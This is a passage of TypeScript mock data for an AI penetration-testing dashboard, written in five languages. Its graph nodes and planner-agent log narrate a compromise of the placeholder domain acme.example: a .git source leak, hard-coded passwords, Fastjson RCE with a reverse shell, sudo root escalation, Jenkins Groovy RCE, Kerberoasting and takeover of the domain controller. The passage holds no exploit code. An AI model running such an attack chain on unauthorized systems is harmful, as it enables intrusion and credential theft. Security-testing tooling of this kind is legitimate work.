      payload: P({ summary: L("www.acme.example .git 源码泄露与硬编码凭据提取",".git exposure on www.acme.example and hard-coded credential extraction","Утечка .git на www.acme.example и извлечение кредов","www.acme.example の .git 漏洩とハードコード凭証抽出","www.acme.example .git 유출·하드코딩 자격증명 추출") }),
      priority: 7,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T20:20:00Z"),
    },

    // ── 2계층 · DMZ 돌파 및 거점 확보 ──
    {
      id: "i7",
      type: "intent",
      payload: P({ summary: L("shop.acme.example 组件指纹识别与 CVE 关联","Component fingerprinting on shop.acme.example and CVE mapping","Фингерпринт компонентов shop.acme.example и сопоставление CVE","shop.acme.example の指紋識別と CVE 突き合わせ","shop.acme.example 구성요소 지문·CVE 연계") }),
      priority: 7,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T14:20:00Z"),
    },
    {
      id: "i8",
      type: "intent",
      payload: P({ summary: L("触发 shop 反序列化 RCE，获取反弹 shell","Trigger the shop deserialization RCE and catch a reverse shell","Триггер deserialization RCE магазина и reverse shell","shop のデシリアライズRCEを発動しリバースシェル取得","shop 역직렬화 RCE 유발, 리버스 셸 획득") }),
      priority: 9,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T15:10:00Z"),
    },
    {
      id: "i9",
      type: "intent",
      payload: P({ summary: L("DMZ 立足点本地信息收集与提权至 root","Local recon on the DMZ foothold and escalation to root","Локальная разведка на плацдарме DMZ и повышение до root","DMZ足がかりのローカル調査と root 昇格","DMZ 거점 로컬 정보수집 및 root 승격") }),
      priority: 8,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T16:00:00Z"),
    },

    // ── 3계층 · 내부망 측면 심화(다계층 테스트)──
    {
      id: "i10",
      type: "intent",
      payload: P({ summary: L("以立足点为 pivot 做内网主机发现","Discover internal hosts pivoting through the foothold","Обнаружение внутренних хостов через плацдарм","足がかりを pivot に内部ホスト発見","거점을 pivot으로 내부 호스트 발견") }),
      priority: 8,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T20:30:00Z"),
    },
    {
      id: "i11",
      type: "intent",
      payload: P({ summary: L("内网凭据复用与密码喷洒","Internal credential reuse and password spraying","Переиспользование кредов и password spraying внутри","内部での凭証使い回しとパスワードスプレー","내부 자격증명 재사용·패스워드 스프레이") }),
      priority: 8,
      state: "running",
      origin: "planner",
      ts: T("2026-07-26T03:40:00Z"),
    },
    {
      id: "i12",
      type: "intent",
      payload: P({ summary: L("内部 Jenkins 未授权 Groovy 脚本执行(RCE)","Unauthenticated Groovy execution on internal Jenkins (RCE)","Неавторизованный Groovy на внутреннем Jenkins (RCE)","内部Jenkinsの無認証Groovy実行(RCE)","내부 Jenkins 무인증 Groovy 실행(RCE)") }),
      priority: 9,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T21:30:00Z"),
    },
    {
      id: "i13",
      type: "intent",
      payload: P({ summary: L("对域服务账号做 Kerberoasting 并离线破解","Kerberoast the domain service account and crack offline","Kerberoasting сервисной УЗ и офлайн-взлом","ドメインサービスアカウントへ Kerberoasting とオフライン解読","도메인 서비스 계정 Kerberoasting·오프라인 크랙") }),
      priority: 8,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T22:40:00Z"),
    },
    {
      id: "i14",
      type: "intent",
      payload: P({ summary: L("用域管理员凭据登录并控制域控 DC01","Log in with domain admin credentials and control DC01","Войти с кредами доменного админа и взять DC01","Domain Admin 凭証で DC01 にログインし掌握","도메인 관리자 자격증명으로 DC01 장악") }),
      priority: 10,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T23:50:00Z"),
    },

    // ── 사실 ──
    {
      id: "fa1",
      type: "fact",
      payload: P({ summary: L("发现子域 admin.acme.example（Element-UI 后台）","Discovered subdomain admin.acme.example (Element-UI admin)","Найден поддомен admin.acme.example (админка на Element-UI)","サブドメ admin.acme.example を発見（Element-UI 管理）","서브도메인 admin.acme.example 발견(Element-UI 관리자)") }),
      priority: 0,
      state: "open",
      origin: "work#1",
      ts: T("2026-07-24T09:40:00Z"),
    },
    {
      id: "fa2",
      type: "fact",
      payload: P({ summary: L("search 页 q 参数为 error-based 注入点(MSSQL)","search page q parameter is an error-based injection point (MSSQL)","Параметр q страницы search — error-based инъекция (MSSQL)","search ページの q は error-based 注入点（MSSQL）","search 페이지 q는 오류 기반 인젝션 포인트(MSSQL)") }),
      priority: 0,
      state: "open",
      origin: "work#4",
      ts: T("2026-07-25T22:05:00Z"),
    },
    {
      id: "faGit",
      type: "fact",
      payload: P({ summary: L(".git 可下载，git-dumper 还原出后端源码",".git is downloadable — git-dumper recovers the backend source",".git доступен — git-dumper восстановил исходники",".git がダウンロード可能。git-dumper でソース復元",".git 다운로드 가능, git-dumper로 소스 복원") }),
      priority: 0,
      state: "open",
      origin: "workG",
      ts: T("2026-07-25T20:30:00Z"),
    },
    {
      id: "faCreds",
      type: "fact",
      payload: P({ summary: L("源码 config.php 硬编码 DB 口令 sa / Acme@2021（疑似内网通用）","config.php hard-codes DB credentials sa / Acme@2021 (likely reused internally)","В config.php захардкожены креды БД sa / Acme@2021 (вероятно, общие внутри)","config.php に DB凭証 sa/Acme@2021 がハードコード（内部共通の可能性）","config.php에 DB 자격증명 sa/Acme@2021 하드코딩(내부 공용 추정)") }),
      priority: 0,
      state: "open",
      origin: "workG",
      ts: T("2026-07-25T20:35:00Z"),
    },
    {
      id: "fa3",
      type: "fact",
      payload: P({ summary: L("shop 指纹命中 Fastjson 1.2.24（存在已知反序列化 RCE）","shop fingerprint matches Fastjson 1.2.24 (known deserialization RCE)","Отпечаток магазина — Fastjson 1.2.24 (известный deserialization RCE)","shop の指紋が Fastjson 1.2.24 に一致（既知デシリアライズRCE）","shop 지문이 Fastjson 1.2.24 일치(알려진 역직렬화 RCE)") }),
      priority: 0,
      state: "open",
      origin: "work#6",
      ts: T("2026-07-25T14:40:00Z"),
    },
    {
      id: "fa4",
      type: "fact",
      payload: P({ summary: L("反弹 shell 成功：www-data@dmz-web01(10.0.20.15)，位于 DMZ 段","Reverse shell succeeded: www-data@dmz-web01 (10.0.20.15), in the DMZ segment","Reverse shell получен: www-data@dmz-web01 (10.0.20.15), сегмент DMZ","リバースシェル成功：www-data@dmz-web01(10.0.20.15)、DMZ セグメント","리버스 셸 성공: www-data@dmz-web01(10.0.20.15), DMZ 구간") }),
      priority: 0,
      state: "open",
      origin: "work#7",
      ts: T("2026-07-25T15:40:00Z"),
    },
    {
      id: "fa5",
      type: "fact",
      payload: P({ summary: L("sudo -l：(ALL) NOPASSWD: /usr/bin/python3 → 可提权 root","sudo -l: (ALL) NOPASSWD: /usr/bin/python3 — root escalation possible","sudo -l: (ALL) NOPASSWD: /usr/bin/python3 — возможно повышение до root","sudo -l：(ALL) NOPASSWD: /usr/bin/python3 → root 昇格可","sudo -l: (ALL) NOPASSWD: /usr/bin/python3 → root 승격 가능") }),
      priority: 0,
      state: "open",
      origin: "work#8",
      ts: T("2026-07-25T16:20:00Z"),
    },
    {
      id: "fa6",
      type: "fact",
      payload: P({ summary: L("立足点第二网卡直连内网 10.10.10.0/24（跨越 DMZ 边界）","The foothold's second NIC reaches 10.10.10.0/24 directly (across the DMZ boundary)","Вторая NIC плацдарма смотрит в 10.10.10.0/24 (за границей DMZ)","足がかりの第2NICが内部 10.10.10.0/24 に直結（DMZ 境界越え）","거점의 두 번째 NIC가 내부 10.10.10.0/24 직결(DMZ 경계 넘음)") }),
      priority: 0,
      state: "open",
      origin: "work#9",
      ts: T("2026-07-25T20:40:00Z"),
    },
    {
      id: "fa7",
      type: "fact",
      payload: P({ summary: L("内网存活：10.10.10.10 DC01(域控) / 10.10.10.5 FS01(SMB) / 10.10.10.20 JENKINS","Live internal hosts: 10.10.10.10 DC01 (domain controller) / 10.10.10.5 FS01 (SMB) / 10.10.10.20 JENKINS","Живые узлы: 10.10.10.10 DC01 (контроллер домена) / 10.10.10.5 FS01 (SMB) / 10.10.10.20 JENKINS","内部存活：10.10.10.10 DC01(ドメコン) / 10.10.10.5 FS01(SMB) / 10.10.10.20 JENKINS","내부 생존: 10.10.10.10 DC01(도메인 컨트롤러) / 10.10.10.5 FS01(SMB) / 10.10.10.20 JENKINS") }),
      priority: 0,
      state: "open",
      origin: "work#9",
      ts: T("2026-07-25T21:00:00Z"),
    },
    {
      id: "fa8",
      type: "fact",
      payload: P({ summary: L("JENKINS 控制台 /script 无鉴权，可直接执行 Groovy","JENKINS console /script has no authentication — Groovy executes directly","Консоль JENKINS /script без аутентификации — Groovy исполняется напрямую","JENKINS コンソール /script は無認証。Groovy を直接実行可","JENKINS 콘솔 /script 무인증, Groovy 직접 실행 가능") }),
      priority: 0,
      state: "open",
      origin: "work#11",
      ts: T("2026-07-25T21:45:00Z"),
    },
    {
      id: "fa9",
      type: "fact",
      payload: P({ summary: L("从 Jenkins 凭据库导出域账号 acme\\svc_deploy 明文口令","Exported plaintext password of domain account acme\\svc_deploy from the Jenkins credential store","Из хранилища Jenkins экспортирован пароль доменной УЗ acme\\svc_deploy","Jenkins の凭証ストアからドメイン acme\\svc_deploy の平文パスを抽出","Jenkins 자격증명 저장소에서 도메인 계정 acme\\svc_deploy 평문 암호 추출") }),
      priority: 0,
      state: "open",
      origin: "work#11",
      ts: T("2026-07-25T22:10:00Z"),
    },
    {
      id: "fa10",
      type: "fact",
      payload: P({ summary: L("Kerberoast 到 svc_sql 的 TGS，hashcat 破出口令 Sql@2020","Kerberoasted svc_sql's TGS; hashcat cracked the password Sql@2020","Получен TGS svc_sql; hashcat вскрыл пароль Sql@2020","svc_sql の TGS を取得、hashcat で Sql@2020 を解読","svc_sql TGS 획득, hashcat으로 Sql@2020 크랙") }),
      priority: 0,
      state: "open",
      origin: "work#12",
      ts: T("2026-07-25T23:20:00Z"),
    },

    // ── 취약점 ──
    {
      id: "fi1",
      type: "finding",
      payload: P({ summary: L("后台默认口令 admin/admin123","Admin panel default credentials admin/admin123","Дефолтные креды админки admin/admin123","管理画面の既定パス admin/admin123","관리자 기본 계정 admin/admin123") }),
      priority: 0,
      state: "confirmed",
      origin: "work#2",
      ts: T("2026-07-26T03:50:00Z"),
    },
    {
      id: "fi2",
      type: "finding",
      payload: P({ summary: L("SQL 注入（search q）可读 acme_prod 库","SQL injection (search q) can read the acme_prod database","SQLi (search q) читает базу acme_prod","SQLi（search q）で acme_prod DB が読める","SQL 인젝션(search q)으로 acme_prod DB 읽기 가능") }),
      priority: 0,
      state: "confirmed",
      origin: "work#4",
      ts: T("2026-07-26T01:20:00Z"),
    },
    {
      id: "fi3",
      type: "finding",
      payload: P({ summary: L("IDOR：/v1/orders?id= 可越权读他人订单","IDOR: /v1/orders?id= reads other users' orders","IDOR: /v1/orders?id= читает чужие заказы","IDOR：/v1/orders?id= で他ユーザーの注文が読める","IDOR: /v1/orders?id=로 타인 주문 읽기 가능") }),
      priority: 0,
      state: "confirmed",
      origin: "work#5",
      ts: T("2026-07-26T02:44:00Z"),
    },
    {
      id: "fiSrc",
      type: "finding",
      payload: P({ summary: L("源码泄露 + 硬编码数据库凭据（sa/Acme@2021）","Source disclosure + hard-coded DB credentials (sa/Acme@2021)","Утечка исходников + захардкоженные креды БД (sa/Acme@2021)","ソース漏洩＋ハードコードDB凭証（sa/Acme@2021）","소스 유출 + 하드코딩 DB 자격증명(sa/Acme@2021)") }),
      priority: 0,
      state: "confirmed",
      origin: "workG",
      ts: T("2026-07-25T20:36:00Z"),
    },
    {
      id: "fiRce",
      type: "finding",
      payload: P({ summary: L("shop Fastjson 反序列化 RCE，获得服务器命令执行","shop Fastjson deserialization RCE — command execution on the server","shop Fastjson deserialization RCE — исполнение команд на сервере","shop Fastjson デシリアライズRCE、サーバーでコマンド実行","shop Fastjson 역직렬화 RCE, 서버 명령 실행") }),
      priority: 0,
      state: "confirmed",
      origin: "work#7",
      ts: T("2026-07-25T15:40:00Z"),
    },
    {
      id: "fiPriv",
      type: "finding",
      payload: P({ summary: L("DMZ 立足点本地提权至 root（sudo NOPASSWD 错配）","Local root escalation on the DMZ foothold (sudo NOPASSWD misconfiguration)","Локальное повышение до root на DMZ (ошибка sudo NOPASSWD)","DMZ足がかりでのローカル root 昇格（sudo NOPASSWD 誤設定）","DMZ 거점 로컬 root 승격(sudo NOPASSWD 오설정)") }),
      priority: 0,
      state: "confirmed",
      origin: "work#8",
      ts: T("2026-07-25T16:20:00Z"),
    },
    {
      id: "fiJenkins",
      type: "finding",
      payload: P({ summary: L("内部 Jenkins 未授权 Groovy → 服务器 RCE","Internal Jenkins unauthenticated Groovy → server RCE","Внутренний Jenkins без авторизации Groovy → RCE сервера","内部Jenkins 無認証 Groovy → サーバーRCE","내부 Jenkins 무인증 Groovy → 서버 RCE") }),
      priority: 0,
      state: "confirmed",
      origin: "work#11",
      ts: T("2026-07-25T21:50:00Z"),
    },
    {
      id: "fiKerb",
      type: "finding",
      payload: P({ summary: L("Kerberoasting 破解域服务账号 svc_sql 口令","Kerberoasting cracked the domain service account svc_sql password","Kerberoasting вскрыл пароль сервисной УЗ svc_sql","Kerberoasting でドメインサービスアカウント svc_sql のパスを解読","Kerberoasting으로 svc_sql 암호 크랙") }),
      priority: 0,
      state: "confirmed",
      origin: "work#12",
      ts: T("2026-07-25T23:20:00Z"),
    },
    {
      id: "fiDC",
      type: "finding",
      payload: P({ summary: L("拿下域控 DC01（Domain Admin）—— 内部靶标达成","Domain controller DC01 compromised (Domain Admin) - objective achieved","Контроллер домена DC01 захвачен (Domain Admin) - цель достигнута","ドメコントローラ DC01 乗っ取り（Domain Admin）- 内部標的達成","도메인 컨트롤러 DC01 장악(Domain Admin) - 내부 표적 달성") }),
      priority: 0,
      state: "confirmed",
      origin: "work#13",
      ts: T("2026-07-26T00:20:00Z"),
    },

    // ── 힌트(메인 agent가 주입)──
    {
      id: "h1",
      type: "hint",
      payload: P({ summary: L("后台是 Element-UI，优先跑默认口令表","The admin panel is Element-UI — try the default credential list first","Админка на Element-UI — начните со списка дефолтных паролей","管理画面は Element-UI。既定パスリストを優先","관리자 Element-UI. 기본 암호 목록 우선 시도") }),
      priority: 5,
      state: "consumed",
      origin: "mainagent",
      ts: T("2026-07-26T03:20:00Z"),
    },
    {
      id: "h2",
      type: "hint",
      payload: P({ summary: L("内网优先打 Jenkins：未授权 /script 直接 Groovy RCE","Hit Jenkins first inside: unauthenticated /script gives direct Groovy RCE","Внутри сначала Jenkins: неавторизованный /script даёт Groovy RCE","内部はまず Jenkins。無認証 /script で直接 Groovy RCE","내부에선 Jenkins 우선: 무인증 /script로 Groovy RCE") }),
      priority: 6,
      state: "consumed",
      origin: "mainagent",
      ts: T("2026-07-25T21:20:00Z"),
    },
    {
      id: "h3",
      type: "hint",
      payload: P({ summary: L("源码里那组 DB 口令拿去内网喷洒，大概率通用","Spray the DB password from the source internally — likely reused","Пароль БД из исходников — на spray внутри, скорее всего подходит","ソース内の DB パスワードを内部へスプレー。共通の可能性大","소스의 DB 암호로 내부 스프레이, 재사용 가능성 높음") }),
      priority: 6,
      state: "consumed",
      origin: "mainagent",
      ts: T("2026-07-25T23:10:00Z"),
    },
  ],
  edges: [
    // 루트 → 목표
    { src: "root", dst: "g1", rel: "spawns" },
    { src: "root", dst: "g2", rel: "spawns" },
    { src: "root", dst: "g3", rel: "spawns" },
    { src: "root", dst: "g4", rel: "spawns" },
    // 목표 → 인텐트
    { src: "g1", dst: "i1", rel: "spawns" },
    { src: "g1", dst: "i2", rel: "spawns" },
    { src: "g1", dst: "i3", rel: "spawns" },
    { src: "g2", dst: "i4", rel: "spawns" },
    { src: "g2", dst: "i5", rel: "spawns" },
    { src: "g2", dst: "i6", rel: "spawns" },
    { src: "g3", dst: "i7", rel: "spawns" },
    { src: "g3", dst: "i8", rel: "spawns" },
    { src: "g3", dst: "i9", rel: "spawns" },
    { src: "g4", dst: "i10", rel: "spawns" },
    { src: "g4", dst: "i11", rel: "spawns" },
    { src: "g4", dst: "i12", rel: "spawns" },
    { src: "g4", dst: "i13", rel: "spawns" },
    { src: "g4", dst: "i14", rel: "spawns" },
    // 인텐트 → 사실 / 취약점(산출)
    { src: "i1", dst: "fa1", rel: "yields" },
    { src: "i4", dst: "fa2", rel: "yields" },
    { src: "i2", dst: "fi1", rel: "yields" },
    { src: "i4", dst: "fi2", rel: "yields" },
    { src: "i5", dst: "fi3", rel: "yields" },
    { src: "i6", dst: "faGit", rel: "yields" },
    { src: "i6", dst: "faCreds", rel: "yields" },
    { src: "i6", dst: "fiSrc", rel: "yields" },
    { src: "i7", dst: "fa3", rel: "yields" },
    { src: "i8", dst: "fa4", rel: "yields" },
    { src: "i8", dst: "fiRce", rel: "yields" },
    { src: "i9", dst: "fa5", rel: "yields" },
    { src: "i9", dst: "fiPriv", rel: "yields" },
    { src: "i10", dst: "fa6", rel: "yields" },
    { src: "i10", dst: "fa7", rel: "yields" },
    { src: "i12", dst: "fa8", rel: "yields" },
    { src: "i12", dst: "fa9", rel: "yields" },
    { src: "i12", dst: "fiJenkins", rel: "yields" },
    { src: "i13", dst: "fa10", rel: "yields" },
    { src: "i13", dst: "fiKerb", rel: "yields" },
    { src: "i14", dst: "fiDC", rel: "yields" },
    // 사실 → 새 인텐트(사실에 기반한 다계층 진행)
    { src: "fa3", dst: "i8", rel: "derived_from" },
    { src: "fa4", dst: "i9", rel: "derived_from" },
    { src: "fa4", dst: "i10", rel: "derived_from" },
    { src: "faCreds", dst: "i11", rel: "derived_from" },
    { src: "fa7", dst: "i12", rel: "derived_from" },
    { src: "fa7", dst: "i13", rel: "derived_from" },
    { src: "fa9", dst: "i14", rel: "derived_from" },
    { src: "fa10", dst: "i14", rel: "derived_from" },
    // 힌트 → 인텐트
    { src: "h1", dst: "i2", rel: "derived_from" },
    { src: "h2", dst: "i12", rel: "derived_from" },
    { src: "h3", dst: "i11", rel: "derived_from" },
    // 취약점 → 목표 달성 증명
    { src: "fi1", dst: "g1", rel: "proves" },
    { src: "fiRce", dst: "g3", rel: "proves" },
    { src: "fiDC", dst: "g4", rel: "proves" },
  ],
};

export const intents: TaskNode[] = explorationGraph.nodes.filter((n) => n.type === "intent");
export const frontier: TaskNode[] = explorationGraph.nodes.filter(
  (n) => n.type === "intent" && (n.state === "open" || n.state === "running"),
);

// ── Activity(실행 과정)─────────────────────────────────────────────────────
// 세션은 sessions-tab이 「인텐트」에서 파생하며(session.id = intent.id), transcript = intent_id가
// 일치하는 활동 스트림이다. planner=worker "planner", 메인 agent=worker "mainagent".
// 각 worker 세션에는 전체 도구 실행 체인이 있다(tool_use → tool_result → …→ result).
export const activity: Activity[] = [
  // planner —— 회차별 전체 결정 체인: 현황 읽기 → worker 산출물 가져와 대조 → 목표 판정 → add_intent로 방향 디스패치
  // ── 0회차 · 목표 분해와 첫 인텐트 묶음(2026-07-24 09:12)──
  { seq: 1000, worker: "planner", ts: T("2026-07-24T09:12:10Z"), kind: "round", summary: L("第 0 轮 · 目标拆解","Round 0 · goal decomposition","Раунд 0 · декомпозиция целей","第0ラウンド・目標分解","라운드 0 · 목표 분해") },
  {
    seq: 1001,
    worker: "planner",
    ts: T("2026-07-24T09:12:25Z"),
    kind: "thinking",
    summary:
      "graph_overview: goals는 목표 계층이 이미 분해해 두었습니다. g1「acme.example 관리자 권한 획득」, g2「사용자 민감 데이터 읽기」 모두 open입니다. facts=0이고 recent_facts는 비어 있습니다(그래프가 거의 백지이며 아직 worker 산출물이 없음). 범위 내 자산은 루트 도메인 acme.example + C 클래스 대역 하나뿐입니다. 공격면 1차 판단: www / admin / api / shop / vpn 다섯 입구. 그래프에 fact가 없으므로 【아주 가벼운 읽기 전용 탐침】으로 초기 인텐트를 구체화하기만 하고, plan 안에서 작업 자체를 해치우지는 않겠습니다.",
  },
  {
    seq: 1002,
    worker: "planner",
    ts: T("2026-07-24T09:12:40Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "p0-probe",
    summary: "curl -sI https://acme.example; curl -sI https://admin.acme.example",
    detail: "시작 시점의 현황이 거의 백지라, 읽기 전용 탐침을 3회 이하로 실행해 초기 인텐트의 방향을 보정한다(열거/검증은 worker의 일이므로 하지 않음).",
  },
  {
    seq: 1003,
    worker: "planner",
    ts: T("2026-07-24T09:12:52Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "p0-probe",
    summary:
      "acme.example → 302 → www; Server: nginx/1.24.0\nadmin.acme.example → 200, X-Powered-By 없음, body에서 element-ui/vue 특징 적중",
    detail: "admin은 독립된 관리 콘솔 로그인 페이지다. 다섯 입구가 유효함을 확인했으므로 초기 인텐트 설명을 정확히 쓸 수 있다.",
  },
  {
    seq: 1004,
    worker: "planner",
    ts: T("2026-07-24T09:13:00Z"),
    kind: "tool_use",
    tool: "add_intent",
    tool_use_id: "p0-ai",
    summary: L("add_intent × 4（批量派首批探索方向）","add_intent × 4 (batch-dispatching the first exploration directions)","add_intent × 4 (первая партия направлений)","add_intent × 4（初回探索方向を一括投入）","add_intent × 4(첫 탐색 방향 일괄 발행)"),
    detail:
      "intents=[\n  { summary: 'acme.example 전체 서브도메인 열거 + 생존 호스트 포트/서비스 식별로 공격면 파악', asset_ids: [acme.example], priority: 6 },\n  { summary: 'admin.acme.example 관리 콘솔 기본/약한 비밀번호 테스트(Element-UI 로그인, 캡차 없음)', asset_ids: [admin], priority: 9 },\n  { summary: 'www.acme.example/search q 매개변수 SQL 인젝션 탐침', asset_ids: [www], priority: 8 },\n  { summary: 'api.acme.example 주문 인터페이스 권한 우회(IDOR) 테스트', asset_ids: [api], priority: 8 },\n]\nparent_ids는 모두 비움(최상위의 완전히 새로운 방향이며 폴백으로 origin fact에 연결).",
  },
  {
    seq: 1005,
    worker: "planner",
    ts: T("2026-07-24T09:13:02Z"),
    kind: "tool_result",
    tool: "add_intent",
    tool_use_id: "p0-ai",
    summary: L("4 intents created → ids=[i1, i2, i4, i5]，已连入 frontier","4 intents created → ids=[i1, i2, i4, i5], linked into the frontier","4 намерения созданы → ids=[i1, i2, i4, i5], включены во frontier","4 intent 作成 → ids=[i1, i2, i4, i5]、frontier に接続","intent 4개 생성 → ids=[i1, i2, i4, i5], frontier 연결"),
    detail: "의도적으로 경로를 다양하게 유지한다. i1 정찰 + i2(g1 인증 경로) + i4/i5(g2 데이터 경로)로, 독립된 두 메커니즘을 병행하며 너무 일찍 수렴하지 않는다.",
  },
  {
    seq: 1006,
    worker: "planner",
    ts: T("2026-07-24T09:13:05Z"),
    kind: "text",
    summary:
      L("本轮派生首批 4 条意图：i1 资产侦察、i2 后台口令、i4 注入、i5 API 越权。g1 走 i2、g2 走 i4/i5，双目标各有独立入口在推进。等 worker 产出事实后再据血缘加码。","This round derived the first four intents: i1 asset recon, i2 admin credentials, i4 injection, i5 API IDOR. g1 routes through i2 and g2 through i4/i5 — both goals are advancing via independent entries. Escalation follows the lineage once workers return facts.","В этом раунде порождены первые четыре намерения: i1 разведка активов, i2 креды админки, i4 инъекции, i5 API IDOR. g1 идёт через i2, g2 через i4/i5 — обе цели движутся независимыми входами. Расширение — по родословной после возврата фактов.","本ラウンドで最初の 4 intent を派生：i1 アセット偵察、i2 管理画面パス、i4 インジェクション、i5 API 越権。g1 は i2、g2 は i4/i5 経由で独立した入口が進行中。worker のファクト返却後に系譜に基づき拡大。","이번 라운드에서 첫 4개 intent 파생: i1 자산 정찰, i2 관리자 암호, i4 인젝션, i5 API IDOR. g1은 i2, g2는 i4/i5 경유로 독립 입구 진행 중. worker 팩트 반환 후 계보에 따라 확대."),
  },

  // ── 1회차 · 공격면 확대(2026-07-25 14:12)──
  { seq: 1100, worker: "planner", ts: T("2026-07-25T14:12:00Z"), kind: "round", summary: L("第 1 轮 · 攻击面加码","Round 1 · escalating the attack surface","Раунд 1 · расширение поверхности атаки","第1ラウンド・攻撃面の拡大","라운드 1 · 공격면 확대") },
  {
    seq: 1101,
    worker: "planner",
    ts: T("2026-07-25T14:12:15Z"),
    kind: "thinking",
    summary:
      L("对照 recent_facts：workG 交回 faGit「.git 可下载，git-dumper 还原出后端源码」与 faCreds「config.php 硬编码 sa/Acme@2021（疑似内网通用）」；work#6 指纹交回 fa3「shop 命中 Fastjson 1.2.24（存在已知反序列化 RCE）」。两条【材料性新机理】：① 硬编码 DB 口令可能横跨内网复用；② Fastjson 有成熟 RCE 打法。这打开一条与现有认证/注入路线【本质不同】的入口——从 shop 直接 RCE 突破进 DMZ。先拉 faGit 详情核实产物。","Cross-checking recent_facts: workG returned faGit \".git is downloadable, git-dumper recovered the backend source\" and faCreds \"config.php hard-codes sa/Acme@2021 (likely reused internally)\"; work#6's fingerprinting returned fa3 \"shop matches Fastjson 1.2.24 (known deserialization RCE)\". Two material new mechanisms: ① the hard-coded DB password may be reused across the internal network; ② Fastjson has a mature RCE playbook. This opens an entry fundamentally different from the current auth/injection routes — breaking straight into the DMZ via shop RCE. Pulling faGit details to verify the artifacts first.","Сверка recent_facts: workG вернул faGit «.git доступен, git-dumper восстановил исходники» и faCreds «config.php с sa/Acme@2021 (вероятно, общие внутри)»; work#6 вернул fa3 «shop — Fastjson 1.2.24 (известный deserialization RCE)». Два существенных новых механизма: ① пароль БД может быть общим внутри сети; ② у Fastjson есть зрелый RCE-плейбук. Это вход, принципиально отличный от текущих маршрутов аутентификации/инъекций — прямой прорыв в DMZ через RCE магазина. Сначала проверим артефакты через faGit.","recent_facts 照合：workG が faGit「.git がダウンロード可能、git-dumper でバックエンドソース復元」と faCreds「config.php に sa/Acme@2021 をハードコード（内部共通の可能性）」を返却。work#6 の指紋は fa3「shop が Fastjson 1.2.24 に一致（既知デシリアライズRCE あり）」を返却。【材料的な新機構】が 2 つ：① ハードコード DB パスワードは内部横断で再利用の可能性。② Fastjson には成熟した RCE 手法が存在。これは既存の認証・注入ルートと【本質的に異なる】入口 — shop から直接 RCE で DMZ へ突破。まず faGit の詳細で産物を検証します。","recent_facts 대조: workG가 faGit '.git 다운로드 가능, git-dumper로 백엔드 소스 복원'과 faCreds 'config.php에 sa/Acme@2021 하드코딩(내부 공용 추정)' 반환. work#6 지문은 fa3 'shop이 Fastjson 1.2.24 일치(알려진 역직렬화 RCE 존재)' 반환. 【실질적 신규 기제】 2가지: ① 하드코딩 DB 암호는 내부망 전반 재사용 가능성. ② Fastjson은 성숙한 RCE 플레이북 존재. 기존 인증·인젝션 경로와 【본질적으로 다른】 입구 — shop에서 직접 RCE로 DMZ 돌파. 먼저 faGit 상세로 산출물 검증."),
  },
  {
    seq: 1102,
    worker: "planner",
    ts: T("2026-07-25T14:12:28Z"),
    kind: "tool_use",
    tool: "node_detail",
    tool_use_id: "p1-nd",
    summary: L("node_detail(faGit) —— 核对 workG 的源码还原产物","node_detail(faGit) — verifying the recovered source artifacts","node_detail(faGit) — проверка восстановленных исходников","node_detail(faGit) — ソース復元产物の照合","node_detail(faGit) - 소스 복원 산출물 대조"),
    detail: "add_intent 전에 worker가 실제로 무엇을 복원했는지 먼저 확인해, 핑거프린트만으로 방향을 추측하지 않는다.",
  },
  {
    seq: 1103,
    worker: "planner",
    ts: T("2026-07-25T14:12:35Z"),
    kind: "tool_result",
    tool: "node_detail",
    tool_use_id: "p1-nd",
    summary:
      "faGit 증거: git-dumper가 config.php / db.php / order_api.php를 복원함. config.php 안에 $db=['host'=>'10.10.10.5','user'=>'sa','pass'=>'Acme@2021']",
    detail: "하드코딩이 내부망 10.10.10.5(FS01)를 가리켜 faCreds의 「내부망 공용」 추정을 뒷받침한다. RCE에 성공하면 이 자격 증명을 재사용해 볼 가치가 있다.",
  },
  {
    seq: 1104,
    worker: "planner",
    ts: T("2026-07-25T14:12:50Z"),
    kind: "tool_use",
    tool: "add_intent",
    tool_use_id: "p1-ai",
    summary: L("add_intent × 2（Fastjson 突破链，串行分步先派可执行一步）","add_intent × 2 (Fastjson breakout chain — dispatch the executable step first)","add_intent × 2 (цепочка Fastjson — сначала исполняемый шаг)","add_intent × 2（Fastjson 突破連鎖、実行可能ステップを先行投入）","add_intent × 2(Fastjson 돌파 체인, 실행 가능 단계 선행 발행)"),
    detail:
      "intents=[\n  { summary: 'shop.acme.example 컴포넌트 핑거프린트 심층 분석 + Fastjson 1.2.24 CVE 정밀 연관(gadget 체인 확인)', asset_ids: [shop], parent_ids: [fa3], priority: 7 },\n  { summary: 'Fastjson 역직렬화 payload를 구성해 shop RCE를 유발하고 리버스 셸 확보', asset_ids: [shop], parent_ids: [fa3], priority: 9 },\n]\n참고: 의존성이 강한 직렬 체인이므로 TodoWrite에 『핑거프린트→RCE→거점 권한 상승』 세 단계를 기록했고, 이번 회차에는 앞의 두 단계만 디스패치함(권한 상승은 shell 산출물에 의존하므로 다음 회차에 디스패치).",
  },
  {
    seq: 1105,
    worker: "planner",
    ts: T("2026-07-25T14:12:52Z"),
    kind: "tool_result",
    tool: "add_intent",
    tool_use_id: "p1-ai",
    summary: L("2 intents created → ids=[i7, i8]，已由 fa3 连入血缘","2 intents created → ids=[i7, i8], linked into the lineage via fa3","2 намерения созданы → ids=[i7, i8], вписаны в родословную через fa3","2 intent 作成 → ids=[i7, i8]、fa3 経由でリネージ接続","intent 2개 생성 → ids=[i7, i8], fa3로 계보 연결"),
  },
  {
    seq: 1106,
    worker: "planner",
    ts: T("2026-07-25T14:13:00Z"),
    kind: "text",
    summary:
      "현황 상향: 소스 코드 + 하드코딩된 내부망 비밀번호 + Fastjson RCE가 완전히 새로운 돌파 경로를 이룹니다. 목표 계층에 g3「외부에서 DMZ 돌파 후 내부 거점 확보」 등록을 요청했고, i7(핑거프린트/CVE 연관)과 i8(RCE 유발)을 디스패치했습니다. DMZ 권한 상승 단계는 shell에 의존하므로 할 일에 적어 두고 다음 회차에 디스패치합니다.",
  },

